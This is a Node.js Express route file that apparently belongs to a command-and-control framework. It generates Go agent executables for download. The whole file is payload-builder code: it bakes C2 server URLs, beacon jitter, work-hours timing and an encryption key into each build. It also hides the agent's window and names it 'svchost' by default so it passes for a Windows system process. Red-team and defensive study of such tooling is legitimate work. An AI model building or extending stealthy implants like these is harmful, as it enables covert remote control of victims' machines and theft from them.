const express = require('express');
const router = express.Router();
const { execFile } = require('child_process');
const path = require('path');
const fs = require('fs');
const { v4: uuidv4 } = require('uuid');
const crypto = require('crypto');
const { verifyToken } = require('../middleware/auth');
const { PSK } = require('../config/crypto');

// Directory for generated payloads
const PAYLOAD_DIR = path.join(__dirname, '../../payloads');
if (!fs.existsSync(PAYLOAD_DIR)) {
  fs.mkdirSync(PAYLOAD_DIR, { recursive: true });
}

/**
 * GET /api/payloads/config
 * Returns non-secret server payload defaults (PSK fingerprint)
 */
router.get('/config', verifyToken, (req, res) => {
  const pskFingerprint = crypto.createHash('sha256').update(PSK).digest('hex').slice(0, 12);
  res.json({
    pskFingerprint,
    isDefaultPsk: PSK === 'bytecode-c2-project-secret-key!!',
  });
});

/**
 * POST /api/payloads/generate
 * Triggers a Go build for a new agent
 */
router.post('/generate', verifyToken, async (req, res) => {
  const { 
    serverUrls, 
    serverUrl,
    showGui, 
    interval = 10, 
    jitter = 15,
    psk,
    discoveryUrl,
    agentName = 'svchost',
    workHours
  } = req.body;

  const finalUrls = serverUrls || serverUrl;

  if (!finalUrls) {
    return res.status(400).json({ 
      error: 'Server URLs are required', 
      received_keys: Object.keys(req.body) 
    });
  }

  const payloadId = uuidv4();
  // Ensure we use the custom name if provided, otherwise a default
  const baseName = agentName.replace(/[^a-zA-Z0-9_-]/g, '') || 'bytecode-agent';
  const outputName = `${baseName}-${payloadId.slice(0, 8)}.exe`;
  const outputPath = path.join(PAYLOAD_DIR, outputName);
  
  // Path to the agent source
  const agentSourceDir = path.join(__dirname, '../../../agent');
  
  // Calculate BeaconMax based on jitter %
  const beaconMin = parseInt(interval);
  const beaconMax = Math.ceil(beaconMin + (beaconMin * (parseInt(jitter) / 100)));

  // Construct the go build command
  let ldflags = `-X 'bytecode-agent/internal/config.DefaultServerURL=${finalUrls}'`;
  ldflags += ` -X 'bytecode-agent/internal/config.DefaultBeaconMin=${beaconMin}'`;
  ldflags += ` -X 'bytecode-agent/internal/config.DefaultBeaconMax=${beaconMax}'`;
  
  if (psk) {
    ldflags += ` -X 'bytecode-agent/internal/config.DefaultEncryptionKey=${psk}'`;
  }
  
  if (discoveryUrl) {
    ldflags += ` -X 'bytecode-agent/internal/config.DefaultDiscoveryURL=${discoveryUrl}'`;
  }

  if (workHours && workHours.enabled) {
    ldflags += ` -X 'bytecode-agent/internal/config.DefaultWorkHoursEnabled=true'`;
    ldflags += ` -X 'bytecode-agent/internal/config.DefaultWorkHoursStart=${workHours.start}'`;
    ldflags += ` -X 'bytecode-agent/internal/config.DefaultWorkHoursEnd=${workHours.end}'`;
  }
  
  if (showGui) {
    ldflags += ` -X 'bytecode-agent/internal/config.DebugMode=true'`;
  } else {
    ldflags += ` -H=windowsgui`;
  }

  const goArgs = ['build', `-ldflags=${ldflags}`, '-o', outputPath, './cmd/agent'];

  console.log(`[PAYLOAD] Generating: ${outputName} for ${finalUrls} (GUI: ${showGui})`);

  execFile('go', goArgs, { cwd: agentSourceDir }, (error, stdout, stderr) => {
    if (error) {
      console.error(`[PAYLOAD] Build error: ${stderr}`);
      return res.status(500).json({ 
        error: 'Build failed', 
        details: stderr 
      });
    }

    console.log(`[PAYLOAD] Build successful: ${outputName}`);
    res.json({ 
      success: true, 
      downloadUrl: `/api/payloads/download/${outputName}`,
      filename: outputName,
      showGui: showGui
    });
  });
});

/**
 * GET /api/payloads/download/:filename
 * Downloads a generated payload
 */
router.get('/download/:filename', verifyToken, (req, res) => {
  const safeFilename = path.basename(req.params.filename);
  const filePath = path.join(PAYLOAD_DIR, safeFilename);

  if (!fs.existsSync(filePath)) {
    return res.status(404).json({ error: 'File not found' });
  }

  res.download(filePath);
});

module.exports = router;
